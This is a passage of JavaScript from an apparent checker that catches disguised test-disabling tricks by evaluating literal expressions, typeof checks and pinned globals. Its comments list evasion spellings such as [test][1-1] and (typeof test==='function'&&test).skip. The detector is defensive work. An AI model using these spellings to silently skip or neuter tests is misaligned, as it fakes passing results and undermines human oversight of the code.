          const as = /\bas\s+([A-Za-z_$][\w$]*)/
            .exec(entry);
          const plain = /^\s*([A-Za-z_$][\w$]*)\s*$/
            .exec(entry);
          if (as) names.add(as[1]);
          else if (plain && plain[1] !== 'type') {
            names.add(plain[1]);
          }
        }
      }
      const head = clause.replace(/\{[\s\S]*?\}/, ' ');
      const ns = /\*\s+as\s+([A-Za-z_$][\w$]*)/
        .exec(head);
      if (ns) names.add(ns[1]);
      const dflt = /^\s*([A-Za-z_$][\w$]*)/
        .exec(head);
      if (dflt && dflt[1] !== 'from') names.add(dflt[1]);
    }
    // Arrow parameters, both spellings.
    for (const m of src.matchAll(
        /(?:^|[^\w$.])([A-Za-z_$][\w$]*)\s*=>/g)) {
      names.add(m[1]);
    }
    for (const m of src.matchAll(/\)\s*=>/g)) {
      const open = match.get(m.index);
      if (open !== undefined) {
        paramNames(src.slice(open + 1, m.index));
      }
    }
    // Method parameters: name(params) { — a call
    // followed by a block reads the same and counts
    // conservatively; a parameter list that is no
    // binding list (a member/call argument) does not.
    const NOT_METHOD = new Set([
      'if', 'for', 'while', 'switch', 'catch', 'with',
      'function', 'return', 'typeof', 'new', 'delete',
      'void', 'in', 'of', 'instanceof', 'await',
      'yield', 'else', 'do', 'case', 'throw'
    ]);
    for (const m of src.matchAll(
        /([A-Za-z_$][\w$]*)\s*\(/g)) {
      if (NOT_METHOD.has(m[1])) continue;
      const open = m.index + m[0].length - 1;
      const close = match.get(open);
      if (close === undefined ||
          !/^\s*\{/.test(src.slice(close + 1,
            close + 32))) {
        continue;
      }
      const params = src.slice(open + 1, close);
      const parts = params.trim() === ''
        ? [] : splitParts(params, 0);
      const bindingList = parts.every((part) => {
        let s = part.text.trim();
        if (s.startsWith('...')) s = s.slice(3).trim();
        const eq = topLevelAt(s, '=');
        if (eq !== -1) s = s.slice(0, eq).trim();
        return /^[A-Za-z_$][\w$]*$/.test(s) ||
          ((s[0] === '[' || s[0] === '{') &&
           s[s.length - 1] === pairs[s[0]]);
      });
      if (bindingList) paramNames(params);
    }
    // Bare assignments and updates create the global
    // in sloppy mode; a for-of/in head assigns too.
    for (const m of src.matchAll(
        /(?<![\w$.])([A-Za-z_$][\w$]*)\s*(?:=(?![=>])|\+\+|--|[-+*/%&|^]=|<<=|>>=|>>>=|\*\*=|&&=|\|\|=|\?\?=)/g)) {
      names.add(m[1]);
    }
    for (const m of src.matchAll(
        /(?:\+\+|--)\s*([A-Za-z_$][\w$]*)/g)) {
      names.add(m[1]);
    }
    for (const m of src.matchAll(
        /\bfor\s*\(\s*(?:await\s+)?([A-Za-z_$][\w$]*)\s+(?:of|in)\b/g)) {
      names.add(m[1]);
    }
    // Destructuring assignment patterns.
    for (const m of src.matchAll(
        /(?:^|[;{}(\n])\s*(\{[^}]*\}|\[[^\]]*\])\s*=(?![=>])/gm)) {
      bindingNames(m[1], 0);
    }
    return names;
  };
  const isDeclaredName = (name) =>
    declaredNames().has(name);
  // Round-25 متوسط 1: a literal EXPRESSION, evaluated
  // as the runtime evaluates it — arithmetic/bitwise/
  // comparison/logical/ternary/comma over literal
  // scalars ([test][1-1], [test][0*1], [test][~-1],
  // [test][true?0:1], [test][!1?0:1]) and typeof on
  // a binding this gate already pins by name
  // ((typeof test==='function'&&test).skip,
  // [test][typeof test==='function'?0:1], the
  // assert/process/Reflect kin). The index/argument
  // was read as one literal value only, so a compound
  // literal index selected its element while the gate
  // stayed green. Unknown operands stay unknown
  // (which branch runs is dataflow), a short-circuit
  // or ternary decided by a known operand still
  // decides, and a call, assignment, update or a
  // disabling member word anywhere in the expression
  // refuses the evaluation whole — an unwrap that
  // blanks the expression must never blank a
  // disabling call/reference hiding in a dead branch.
  // A bare known binding is a marker consumed only
  // by typeof/equality/logical/ternary; it is never
  // itself a literal scalar.
  const KNOWN_TYPES = {
    'test': 'function', 'it': 'function',
    'describe': 'function', 'suite': 'function',
    't': 'object', 'assert': 'function',
    'process': 'object', 'Object': 'function',
    'Reflect': 'object', 'require': 'function',
    'globalThis': 'object', 'global': 'object',
    // Round-26 متوسط: the conversion globals and
    // their kin, pinned by name the same way — a
    // conversion call is evaluated only while the
    // name carries no declaration in the file (a
    // shadowed String is dataflow again).
    'String': 'function', 'Number': 'function',
    'Boolean': 'function', 'BigInt': 'function',
    'Symbol': 'function', 'Array': 'function',
    'Map': 'function', 'Set': 'function',
    'WeakMap': 'function', 'WeakSet': 'function',
    'WeakRef': 'function',
    'Promise': 'function', 'Date': 'function',
    'RegExp': 'function', 'Error': 'function',
    'Function': 'function', 'Proxy': 'function',
    'parseInt': 'function', 'parseFloat': 'function',
    'isNaN': 'function', 'isFinite': 'function',
    'decodeURIComponent': 'function',
    'encodeURIComponent': 'function',
    'atob': 'function', 'btoa': 'function',
    'setTimeout': 'function', 'setInterval': 'function',
    'clearTimeout': 'function',
    'clearInterval': 'function',
    'queueMicrotask': 'function',
    'structuredClone': 'function', 'fetch': 'function',
    'URL': 'function', 'TextEncoder': 'function',
    'TextDecoder': 'function', 'Buffer': 'function',
    'Math': 'object', 'JSON': 'object',
    'console': 'object', 'Intl': 'object',
    'Atomics': 'object', 'WebAssembly': 'object',
    'crypto': 'object', 'performance': 'object',
    'navigator': 'object'
  };
  const KNOWN_MEMBER_TYPES = {
    'assert.ok': 'function', 'assert.strict': 'function',
    'assert.equal': 'function',
    'assert.deepEqual': 'function',
    'assert.deepStrictEqual': 'function',
    'assert.fail': 'function',
    'process.platform': 'string',
    'process.arch': 'string',
    'process.version': 'string',
    'process.argv': 'object', 'process.env': 'object',
    'process.pid': 'number',
    'Object.assign': 'function',
    'Object.defineProperty': 'function',
    'Object.defineProperties': 'function',
    'Object.keys': 'function',
    'Object.values': 'function',
    'Object.entries': 'function',
    'Object.freeze': 'function',
    'Reflect.get': 'function', 'Reflect.set': 'function',
    'Reflect.apply': 'function',
    'Reflect.construct': 'function',
    'Reflect.defineProperty': 'function',
    'Reflect.deleteProperty': 'function',
    'Reflect.has': 'function',
    'Reflect.ownKeys': 'function',
    'require.resolve': 'function',
    'require.cache': 'object',
    'String.raw': 'function',
    'Number.parseInt': 'function',
    'Number.parseFloat': 'function',
    'Number.isNaN': 'function',
    'Number.isFinite': 'function',
    'JSON.parse': 'function',
    'JSON.stringify': 'function',
    'Math.floor': 'function', 'Math.ceil': 'function',
    'Math.round': 'function', 'Math.trunc': 'function',
    'Math.abs': 'function', 'Math.sign': 'function',
    'Math.max': 'function', 'Math.min': 'function'
  };
  const evaluateLiteralExpr = (part, srcOverride) => {
    if (part.text.length > 1000) return null;
    if (/\b(?:skip|todo|only|mock|constructor|eval|Function|exit|kill|abort|assign|defineProperty|defineProperties|fromCharCode|fromCodePoint)\b/
        .test(part.text)) {
      return null;
    }
    const src = srcOverride !== undefined
      ? srcOverride
      : partSource(part) !== null
        ? partSource(part) : part.text;
    const UNKNOWN = { kind: 'unknown' };
    const lit = (value) => ({
      kind: value === null ? 'null' : typeof value,
      value
    });
    const isLit = (v) => v && [
      'string', 'number', 'boolean', 'null',
      'undefined', 'bigint'
    ].includes(v.kind);
    const truthyOf = (v) => {
      if (isLit(v)) return Boolean(v.value);
      if (v && (v.kind === 'known' ||
          v.kind === 'method' || v.kind === 'array' ||
          v.kind === 'object')) return true;
      return null;
    };
    let pos = 0;
    let token = null;
    let tokenCount = 0;
    const fail = () => { throw new Error('not literal'); };
    const scanTemplateEnd = (at) => {
      const stack = [{ template: true }];
      let i = at + 1;
      while (i < src.length && stack.length > 0) {
        const frame = stack[stack.length - 1];
        const c = src[i];
        if (frame.template) {
          if (c === '\\') i += 2;
          else if (c === '`') { stack.pop(); i++; }
          else if (c === '$' && src[i + 1] === '{') {
            stack.push({ depth: 1 });
            i += 2;
          } else i++;
          continue;
        }
        if (c === "'" || c === '"' || c === '`') {
          if (c === '`') {
            i = scanTemplateEnd(i);
          } else {
            i++;
            while (i < src.length && src[i] !== c &&
                src[i] !== '\n') {
              if (src[i] === '\\') i++;
              i++;
            }
            i++;
          }
        } else if (c === '{') { frame.depth++; i++; }
        else if (c === '}') {
          frame.depth--;
          if (frame.depth === 0) stack.pop();
          i++;
        } else i++;
      }
      return i;
    };
    const nextToken = () => {
      for (;;) {
        while (pos < src.length && /\s/.test(src[pos])) pos++;
        if (src.startsWith('//', pos)) {
          while (pos < src.length && src[pos] !== '\n') pos++;
          continue;
        }
        if (src.startsWith('/*', pos)) {
          const end = src.indexOf('*/', pos + 2);
          if (end === -1) fail();
          pos = end + 2;
          continue;
        }
        break;
      }
      if (++tokenCount > 256) fail();
      if (pos >= src.length) return { type: 'eof' };
      const rest = src.slice(pos);
      const c = src[pos];
      if (c === "'" || c === '"') {
        let i = pos + 1;
        let raw = '';
        while (i < src.length && src[i] !== c) {
          if (src[i] === '\n') fail();
          if (src[i] === '\\') {
            raw += src.slice(i, i + 2);
            i += 2;
          } else {
            raw += src[i];
            i++;
          }
        }
        if (i >= src.length) fail();
        pos = i + 1;
        return { type: 'value',
          value: lit(decodeJsEscapes(raw)) };
      }
      if (c === '`') {
        // Round-26 متوسط: a template whose
        // interpolations are literal expressions
        // (`${0}`, `${String(0)}`) cooks to the string
        // the runtime builds; the raw spelling is kept
        // beside it for String.raw`0`, whose value is
        // the undecoded text. A non-literal
        // interpolation fails the whole evaluation, as
        // before.
        const end = scanTemplateEnd(pos);
        if (src[end - 1] !== '`') fail();
        let cooked = '';
        let raw = '';
        let i = pos + 1;
        let staticRaw = '';
        const flush = () => {
          cooked += decodeJsEscapes(staticRaw);
          raw += staticRaw.replace(/\r\n?/g, '\n');
          staticRaw = '';
        };
        while (i < end - 1) {
          if (src[i] === '\\') {
            staticRaw += src.slice(i, i + 2);
            i += 2;
          } else if (src[i] === '$' && src[i + 1] === '{') {
            flush();
            let depth = 1;
            let j = i + 2;
            while (j < end && depth > 0) {
              const d = src[j];
              if (d === "'" || d === '"') {
                j++;
                while (j < end && src[j] !== d &&
                    src[j] !== '\n') {
                  if (src[j] === '\\') j++;
                  j++;
                }
                j++;
              } else if (d === '`') {
                j = scanTemplateEnd(j);
              } else if (d === '{') { depth++; j++; }
              else if (d === '}') {
                depth--;
                if (depth > 0) j++;
              } else j++;
            }
            if (depth !== 0) fail();
            const innerSrc = src.slice(i + 2, j);
            const inner = evaluateLiteralExpr(
              { text: innerSrc, at: 0 }, innerSrc);
            if (!inner) fail();
            cooked += String(inner.value);
            raw += String(inner.value);
            i = j + 1;
          } else {
            staticRaw += src[i];
            i++;
          }
        }
        flush();
        pos = end;
        return { type: 'value', value: lit(cooked),
          templateRaw: raw };
      }
      const num = /^(?:0[xX][0-9a-fA-F_]+|0[bB][01_]+|0[oO][0-7_]+|(?:\d[\d_]*)?\.\d[\d_]*(?:[eE][+-]?\d+)?|\d[\d_]*(?:\.\d[\d_]*)?(?:[eE][+-]?\d+)?)n?/
        .exec(rest);
      if (num && (/[\d]/.test(c) ||
          (c === '.' && /\d/.test(src[pos + 1] || '')))) {
        pos += num[0].length;
        const clean = num[0].replace(/_/g, '');
        if (clean.endsWith('n')) {
          return { type: 'value', value: {
            kind: 'bigint',
            value: BigInt(clean.slice(0, -1)) } };
        }
        const legacy = /^0([0-7]+)$/.exec(clean);
        return { type: 'value', value: lit(legacy
          ? parseInt(legacy[1], 8) : Number(clean)) };
      }
      const ident = /^(?:[A-Za-z_$]|\\u(?:\{[0-9a-fA-F]+\}|[0-9a-fA-F]{4}))(?:[\w$]|\\u(?:\{[0-9a-fA-F]+\}|[0-9a-fA-F]{4}))*/
        .exec(rest);
      if (ident) {
        pos += ident[0].length;
        return { type: 'ident', raw: ident[0],
          name: decodeJsEscapes(ident[0]) };
      }
      const op = /^(?:===|!==|\*\*=|>>>|<<=|>>=|\.\.\.|=>|\+\+|--|\+=|-=|\*=|\/=|%=|&=|\|=|\^=|&&=|\|\|=|\?\?=|\*\*|<<|>>|<=|>=|==|!=|&&|\|\||\?\?|\?\.)/
        .exec(rest);
      if (op) {
        pos += op[0].length;
        return { type: 'op', op: op[0] };
      }
      if ('+-*/%<>&|^!~?:.,()[]{}='.includes(c)) {
        pos++;
        return { type: 'op', op: c };
      }
      fail();
      return null;
    };
    const peek = () => {
      if (!token) token = nextToken();
      return token;
    };
    const take = () => {
      const t = peek();
      token = null;
      return t;
    };
    const atOp = (...ops) => {
      const t = peek();
      return t.type === 'op' && ops.includes(t.op);
    };
    const expectOp = (op) => {
      if (!atOp(op)) fail();
      take();
    };
    const DANGER_WORDS = new Set([
      'skip', 'todo', 'only', 'mock', 'constructor',
      'eval', 'Function', 'exit', 'kill', 'abort',
      'assign', 'defineProperty', 'defineProperties',
      'fromCharCode', 'fromCodePoint'
    ]);
    const memberOf = (base, key) => {
      if (typeof key === 'string' &&
          DANGER_WORDS.has(key)) fail();
      if (base.kind === 'known') {
        if ((base.name === 'globalThis' ||
            base.name === 'global') &&
            KNOWN_TYPES[key]) {
          return { kind: 'known', name: key,
            type: KNOWN_TYPES[key], viaGlobal: true };
        }
        const name = base.name + '.' + key;
        if (KNOWN_MEMBER_TYPES[name]) {
          return { kind: 'known', name,
            type: KNOWN_MEMBER_TYPES[name],
            viaGlobal: base.viaGlobal === true };
        }
        return UNKNOWN;
      }
      // Round-26 متوسط: a method read on a literal
      // value ('x0'.slice, (0).toString, [0].join) is
      // a marker the call reader below evaluates with
      // the real prototype semantics; uncalled, it is
      // no literal scalar and decides nothing.
      const method = (name) => typeof name === 'string'
        ? { kind: 'method', base, name } : UNKNOWN;
      if (base.kind === 'array') {
        if (key === 'length') {
          return lit(base.elements.length);
        }
        const idx = typeof key === 'number' ? key
          : /^(0|[1-9]\d*)$/.test(String(key))
            ? Number(key) : -1;
        if (idx >= 0 && idx < base.elements.length) {
          const element = base.elements[idx];
          return element.kind === 'hole'
            ? lit(undefined) : element;
        }
        return /^(0|[1-9]\d*)$/.test(String(key))
          ? lit(undefined) : method(key);
      }
      if (base.kind === 'object') {
        return base.props.has(String(key))
          ? base.props.get(String(key)) : method(key);
      }
      if (isLit(base) && base.kind === 'string') {
        if (key === 'length') return lit(base.value.length);
        const idx = typeof key === 'number' ? key
          : /^(0|[1-9]\d*)$/.test(String(key))
            ? Number(key) : -1;
        if (idx >= 0 && idx < base.value.length) {
          return lit(base.value[idx]);
        }
        return /^(0|[1-9]\d*)$/.test(String(key))
          ? lit(undefined) : method(key);
      }
      if (isLit(base) && base.kind !== 'null' &&
          base.kind !== 'undefined') {
        return method(key);
      }
      return UNKNOWN;
    };
    const parsePrimary = () => {
      const t = take();
      if (t.type === 'value') return t.value;
      if (t.type === 'op' && t.op === '(') {
        const value = parseComma();
        expectOp(')');
        return value;
      }
      if (t.type === 'op' && t.op === '[') {
        const elements = [];
        for (;;) {
          if (atOp(']')) { take(); break; }
          if (atOp(',')) {
            // A hole, kept distinct from an undefined
            // element: '0' in [,] is false while
            // '0' in [undefined] is true (round-27).
            elements.push({ kind: 'hole' });
            take();
            continue;
          }
          if (atOp('...')) {
            take();
            const spread = parseTernary();
            if (spread.kind === 'array') {
              elements.push(...spread.elements);
            } else if (isLit(spread) &&
                spread.kind === 'string') {
              for (const ch of spread.value) {
                elements.push(lit(ch));
              }
            } else fail();
          } else {
            elements.push(parseTernary());
          }
          if (atOp(',')) { take(); continue; }
          expectOp(']');
          break;
        }
        return { kind: 'array', elements };
      }
      if (t.type === 'op' && t.op === '{') {
        const props = new Map();
        for (;;) {
          if (atOp('}')) { take(); break; }
          if (atOp('...')) {
            take();
            const spread = parseTernary();
            if (spread.kind === 'object') {
              for (const [k, v] of spread.props) {
                props.set(k, v);
              }
            } else if (spread.kind === 'array') {
              spread.elements.forEach((v, i) =>
                props.set(String(i), v));
            } else fail();
            if (atOp(',')) { take(); continue; }
            expectOp('}');
            break;
          }
          const keyToken = take();
          let key;
          if (keyToken.type === 'ident') key = keyToken.name;
          else if (keyToken.type === 'value' &&
              isLit(keyToken.value)) {
            key = String(keyToken.value.value);
          } else if (keyToken.type === 'op' &&
              keyToken.op === '[') {
            const keyValue = parseComma();
            expectOp(']');
            if (!isLit(keyValue)) fail();
            key = String(keyValue.value);
          } else fail();
          if (DANGER_WORDS.has(key)) fail();
          if (atOp(':')) {
            take();
            props.set(key, parseTernary());
          } else if (atOp(',', '}')) {
            props.set(key, KNOWN_TYPES[key]
              ? { kind: 'known', name: key,
                  type: KNOWN_TYPES[key] }
              : UNKNOWN);
          } else fail();
          if (atOp(',')) { take(); continue; }
          expectOp('}');
          break;
        }
        return { kind: 'object', props };
      }
      if (t.type === 'ident') {
        // Keywords only in their exact spelling: an
        // escaped tru\u0065 is an identifier, not true.
        if (t.raw === 'true') return lit(true);
        if (t.raw === 'false') return lit(false);
        if (t.raw === 'null') return lit(null);
        if (t.raw === 'undefined') return lit(undefined);
        if (t.raw === 'NaN') return lit(NaN);
        if (t.raw === 'Infinity') return lit(Infinity);
        if (['new', 'delete', 'await', 'yield', 'in',
            'instanceof', 'typeof', 'void', 'function',
            'class'].includes(t.raw)) fail();
        if (DANGER_WORDS.has(t.name)) fail();
        if (KNOWN_TYPES[t.name]) {
          return { kind: 'known', name: t.name,
            type: KNOWN_TYPES[t.name] };
        }
        // A bare unknown name: typeof alone may still
        // decide it (round-26), every other use stays
        // unknown through memberOf/applyBinary.
        return { kind: 'unknown', bareName: t.name };
      }
      fail();
      return null;
    };
    // Round-26 متوسط: a call of a conversion global
    // or of a whitelisted method on a literal value,
    // evaluated with the real semantics on the literal
    // arguments only — String(0), Number('0'),
    // parseInt('0'), (0).toString(), [0].join(''),
    // 'x0'.slice(1), '0'.repeat(1). Any other call
    // (test(…), foo(…), a shadowed conversion name, a
    // non-literal argument) is UNKNOWN, never a
    // literal: the expression then decides nothing
    // and no unwrap blanks the call away. A result
    // string is capped so a repeat/pad spelling
    // cannot make the gate build a huge string.
    const NO_JS = Symbol('no-js');
    const valueToJs = (v, depth) => {
      if ((depth || 0) > 8) return NO_JS;
      if (isLit(v)) return v.value;
      if (v && v.kind === 'array') {
        const out = [];
        for (const el of v.elements) {
          const js = valueToJs(el, (depth || 0) + 1);
          if (js === NO_JS) return NO_JS;
          out.push(js);
        }
        return out;
      }
      if (v && v.kind === 'object') {
        const out = {};
        for (const [k, el] of v.props) {
          const js = valueToJs(el, (depth || 0) + 1);
          if (js === NO_JS) return NO_JS;
          out[k] = js;
        }
        return out;
      }
      return NO_JS;
    };
    const jsToValue = (js, depth) => {
      if ((depth || 0) > 8) return UNKNOWN;
      if (js === null || js === undefined ||
          ['string', 'number', 'boolean', 'bigint']
            .includes(typeof js)) {
        if (typeof js === 'string' && js.length > 10000) {
          return UNKNOWN;
        }
        return lit(js);
      }
      if (Array.isArray(js)) {
        return { kind: 'array',
          elements: js.map((el) =>
            jsToValue(el, (depth || 0) + 1)) };
      }
      if (typeof js === 'object') {
        const props = new Map();
        for (const k of Object.keys(js)) {
          props.set(k, jsToValue(js[k],
            (depth || 0) + 1));
        }
        return { kind: 'object', props };
      }
      return UNKNOWN;
    };
    const CONVERSIONS = {
      'String': (a) => String(a[0]),
      'Number': (a) => Number(a[0]),
      'Boolean': (a) => Boolean(a[0]),
      'BigInt': (a) => BigInt(a[0]),
      'parseInt': (a) => parseInt(a[0], a[1]),
      'parseFloat': (a) => parseFloat(a[0]),
      'Number.parseInt': (a) => parseInt(a[0], a[1]),
      'Number.parseFloat': (a) => parseFloat(a[0]),
      'Number.isNaN': (a) => Number.isNaN(a[0]),
      'Number.isFinite': (a) => Number.isFinite(a[0]),
      'isNaN': (a) => isNaN(a[0]),
      'isFinite': (a) => isFinite(a[0]),
      'decodeURIComponent': (a) =>
        decodeURIComponent(a[0]),
      'encodeURIComponent': (a) =>
        encodeURIComponent(a[0]),
      'atob': (a) => atob(a[0]),
      'btoa': (a) => btoa(a[0]),
      'JSON.stringify': (a) => JSON.stringify(a[0]),
      'JSON.parse': (a) => JSON.parse(a[0]),
      'Math.floor': (a) => Math.floor(a[0]),
      'Math.ceil': (a) => Math.ceil(a[0]),
      'Math.round': (a) => Math.round(a[0]),
      'Math.trunc': (a) => Math.trunc(a[0]),
      'Math.abs': (a) => Math.abs(a[0]),
      'Math.sign': (a) => Math.sign(a[0]),
      'Math.max': (a) => Math.max(...a),
      'Math.min': (a) => Math.min(...a)
    };
    const STRING_METHODS = new Set([
      'slice', 'substring', 'substr', 'repeat',
      'charAt', 'at', 'concat', 'trim', 'trimStart',
      'trimEnd', 'padStart', 'padEnd', 'replace',
      'replaceAll', 'split', 'toString', 'valueOf',
      'toLowerCase', 'toUpperCase', 'normalize',
      'startsWith', 'endsWith', 'includes', 'indexOf',
      'lastIndexOf', 'charCodeAt', 'codePointAt'
    ]);
    const NUMBER_METHODS = new Set([
      'toString', 'valueOf', 'toFixed',
      'toExponential', 'toPrecision'
    ]);
    const applyCall = (value, args) => {
      try {
        if (value.kind === 'known' &&
            CONVERSIONS[value.name]) {
          const root = value.name.split('.')[0];
          if (!value.viaGlobal && isDeclaredName(root)) {
            return UNKNOWN;
          }
          if (value.name === 'Boolean' &&
              args.length > 0 &&
              truthyOf(args[0]) !== null) {
            return lit(truthyOf(args[0]));
          }
          const jsArgs = args.map((a) => valueToJs(a, 0));
          if (jsArgs.includes(NO_JS)) return UNKNOWN;
          return jsToValue(
            CONVERSIONS[value.name](jsArgs), 0);
        }
        if (value.kind !== 'method') return UNKNOWN;
        const base = value.base;
        const name = value.name;
        // Array selections keep their element values
        // (a known element stays known, never a
        // stringified guess).
        if (base.kind === 'array') {
          if (name === 'at' && args.length <= 1) {
            const k = args.length === 0
              ? 0 : isLit(args[0])
                ? Math.trunc(Number(args[0].value))
                : NaN;
            if (Number.isNaN(k)) return UNKNOWN;
            const idx = k < 0
              ? base.elements.length + k : k;
            return idx >= 0 && idx < base.elements.length &&
                base.elements[idx].kind !== 'hole'
              ? base.elements[idx] : lit(undefined);
          }
          if (name === 'slice' &&
              args.every((a) => isLit(a))) {
            const jsArgs = args.map((a) => a.value);
            return { kind: 'array',
              elements: base.elements.slice(...jsArgs) };
          }
          if (name === 'concat') {
            const elements = [...base.elements];
            for (const a of args) {
              if (a.kind === 'array') {
                elements.push(...a.elements);
              } else elements.push(a);
            }
            return { kind: 'array', elements };
          }
          if (name === 'flat' &&
              args.every((a) => isLit(a))) {
            const depth = args.length === 0
              ? 1 : Math.max(0, Math.min(
                  Math.trunc(Number(args[0].value)) || 0,
                  8));
            let elements = base.elements;
            for (let d = 0; d < depth; d++) {
              elements = elements.flatMap((el) =>
                el.kind === 'array' ? el.elements : [el]);
            }
            return { kind: 'array', elements };
          }
          if (!['join', 'toString', 'includes',
              'indexOf', 'lastIndexOf'].includes(name)) {
            return UNKNOWN;
          }
        } else if (isLit(base) &&
            base.kind === 'string') {
          if (!STRING_METHODS.has(name)) return UNKNOWN;
          if ((name === 'repeat' || name === 'padStart' ||
              name === 'padEnd') && args.length > 0 &&
              isLit(args[0]) &&
              Number(args[0].value) > 10000) {
            return UNKNOWN;
          }
        } else if (isLit(base) &&
            (base.kind === 'number' ||
             base.kind === 'boolean' ||
             base.kind === 'bigint')) {
          if (!NUMBER_METHODS.has(name)) return UNKNOWN;
        } else if (base.kind === 'object') {
          if (!['toString', 'valueOf', 'hasOwnProperty']
              .includes(name)) {
            return UNKNOWN;
          }
        } else {
          return UNKNOWN;
        }
        const jsBase = valueToJs(base, 0);
        const jsArgs = args.map((a) => valueToJs(a, 0));
        if (jsBase === NO_JS || jsArgs.includes(NO_JS)) {
          return UNKNOWN;
        }
        return jsToValue(jsBase[name](...jsArgs), 0);
      } catch {
        return UNKNOWN;
      }
    };
    const parsePostfix = () => {
      let value = parsePrimary();
      // A call: conversion/method-of-literal reads
      // exactly, every other call is UNKNOWN (the old
      // fail() outcome for the whole expression,
      // without losing a decided short-circuit/ternary
      // branch around it).
      const parseCall = (callee) => {
        expectOp('(');
        const args = [];
        if (!atOp(')')) {
          for (;;) {
            if (atOp('...')) {
              take();
              const spread = parseTernary();
              if (spread.kind === 'array') {
                args.push(...spread.elements);
              } else if (isLit(spread) &&
                  spread.kind === 'string') {
                for (const ch of spread.value) {
                  args.push(lit(ch));
                }
              } else args.push(UNKNOWN);
            } else {
              args.push(parseTernary());
            }
            if (atOp(',')) {
              take();
              if (atOp(')')) break;
              continue;
            }
            break;
          }
        }
        expectOp(')');
        return applyCall(callee, args);
      };
      for (;;) {
        if (atOp('.', '?.')) {
          const optional = take().op === '?.';
          if (optional && atOp('(')) {
            value = parseCall(value);
            continue;
          }
          if (optional && atOp('[')) {
            take();
            const key = parseComma();
            expectOp(']');
            value = isLit(key)
              ? memberOf(value, key.value) : UNKNOWN;
            continue;
          }
          const name = take();
          if (name.type !== 'ident') fail();
          value = memberOf(value, name.name);
        } else if (atOp('[')) {
          take();
          const key = parseComma();
          expectOp(']');
          value = isLit(key)
            ? memberOf(value, key.value) : UNKNOWN;
        } else if (atOp('(')) {
          value = parseCall(value);
        } else if (peek().type === 'value' &&
            peek().templateRaw !== undefined) {
          // A tagged template: String.raw`0` is the raw
          // spelling; any other tag is UNKNOWN.
          const tagged = take();
          value = value.kind === 'known' &&
              value.name === 'String.raw' &&
              (value.viaGlobal ||
               !isDeclaredName('String'))
            ? lit(tagged.templateRaw) : UNKNOWN;
        } else if (atOp('++', '--')) {
          fail();
        } else {
          return value;
        }
      }
    };
    const parseUnary = () => {
      const t = peek();
      if (t.type === 'ident' &&
          (t.raw === 'typeof' || t.raw === 'void')) {
        take();
        const operand = parseUnary();
        if (t.raw === 'void') return lit(undefined);
        if (operand.kind === 'known') {
          return lit(operand.type);
        }
        if (isLit(operand)) return lit(typeof operand.value);
        if (operand.kind === 'array' ||
            operand.kind === 'object') return lit('object');
        if (operand.kind === 'method') {
          return lit('function');
        }
        // Round-26 متوسط: typeof of a bare name
        // declared nowhere in the whole file and no
        // Node global is the literal 'undefined' —
        // the one reference form that does not throw
        // for an undeclared name, so the condition it
        // feeds is decided exactly as spelled.
        if (operand.kind === 'unknown' &&
            operand.bareName &&
            !GLOBAL_NAMES.has(operand.bareName) &&
            !isDeclaredName(operand.bareName)) {
          return lit('undefined');
        }
        return UNKNOWN;
      }
      if (atOp('!', '~', '+', '-')) {
        const op = take().op;
        const operand = parseUnary();
        if (op === '!') {
          const truthy = truthyOf(operand);
          return truthy === null
            ? UNKNOWN : lit(!truthy);
        }
        if (!isLit(operand)) return UNKNOWN;
        try {
          if (op === '~') return lit(~operand.value);
          if (op === '+') return lit(+operand.value);
          return lit(-operand.value);
        } catch {
          return UNKNOWN;
        }
      }
      if (atOp('++', '--')) fail();
      return parsePostfix();
    };
    const PRECEDENCE = {
      '??': 1, '||': 2, '&&': 3, '|': 4, '^': 5,
      '&': 6, '==': 7, '!=': 7, '===': 7, '!==': 7,
      '<': 8, '<=': 8, '>': 8, '>=': 8,
      'in': 8, 'instanceof': 8,
      '<<': 9, '>>': 9, '>>>': 9,
      '+': 10, '-': 10, '*': 11, '/': 11, '%': 11,
      '**': 12
    };
    // Round-27 متوسط: a deterministic condition the
    // earlier rounds did not evaluate — '0' in
    // [test], 'skip' in test, [] instanceof Array —
    // decided its &&/ternary/index exactly while the
    // gate read it as unknown. `in` is read on a
    // literal container (array index/length/hole,
    // object keys, the prototype names every literal
    // carries) and on a pinned binding (the members
    // this gate already pins by name; an unlisted
    // member of a pinned binding stays unknown, it
    // is never claimed absent). instanceof is read
    // for a literal/known left side against an
    // unshadowed constructor global. Anything else
    // stays UNKNOWN, as before.
    const OBJECT_PROTO_NAMES = new Set([
      'constructor', 'toString', 'toLocaleString',
      'valueOf', 'hasOwnProperty', 'isPrototypeOf',
      'propertyIsEnumerable', '__proto__',
      '__defineGetter__', '__defineSetter__',
      '__lookupGetter__', '__lookupSetter__'
    ]);
    const FUNCTION_PROTO_NAMES = new Set([
      'call', 'apply', 'bind', 'toString', 'name',
      'length', 'prototype', 'arguments', 'caller',
      ...OBJECT_PROTO_NAMES
    ]);
    const ARRAY_PROTO_NAMES = new Set([
      'length', 'at', 'concat', 'copyWithin',
      'entries', 'every', 'fill', 'filter', 'find',
      'findIndex', 'findLast', 'findLastIndex',
      'flat', 'flatMap', 'forEach', 'includes',
      'indexOf', 'join', 'keys', 'lastIndexOf',
      'map', 'pop', 'push', 'reduce', 'reduceRight',
      'reverse', 'shift', 'slice', 'some', 'sort',
      'splice', 'toLocaleString', 'toReversed',
      'toSorted', 'toSpliced', 'toString', 'unshift',
      'values', 'with', ...OBJECT_PROTO_NAMES
    ]);
    const KNOWN_PROPS = {
      'test': ['skip', 'todo', 'only', 'mock',
        'describe', 'it', 'suite', 'before', 'after',
        'beforeEach', 'afterEach'],
      'it': ['skip', 'todo', 'only', 'mock',
        'describe', 'it', 'suite', 'before', 'after',
        'beforeEach', 'afterEach'],
      'describe': ['skip', 'todo', 'only', 'mock',
        'describe', 'it', 'suite', 'before', 'after',
        'beforeEach', 'afterEach'],
      'suite': ['skip', 'todo', 'only', 'mock',
        'describe', 'it', 'suite', 'before', 'after',
        'beforeEach', 'afterEach'],
      't': ['skip', 'todo', 'diagnostic', 'plan',
        'assert', 'mock', 'name', 'fullName'],
      'assert': ['ok', 'strict', 'equal', 'notEqual',
        'deepEqual', 'deepStrictEqual',
        'notDeepEqual', 'notDeepStrictEqual', 'fail',
        'throws', 'doesNotThrow', 'rejects',
        'doesNotReject', 'ifError', 'match',
        'doesNotMatch', 'CallTracker'],
      'process': ['exit', 'kill', 'abort', 'env',
        'platform', 'arch', 'argv', 'version',
        'versions', 'pid', 'ppid', 'exitCode', 'cwd',
        'chdir', 'nextTick', 'stdout', 'stderr',
        'stdin', 'hrtime', 'uptime', 'memoryUsage',
        'config', 'features', 'release', 'title',
        'execPath', 'execArgv', 'argv0', 'connected',
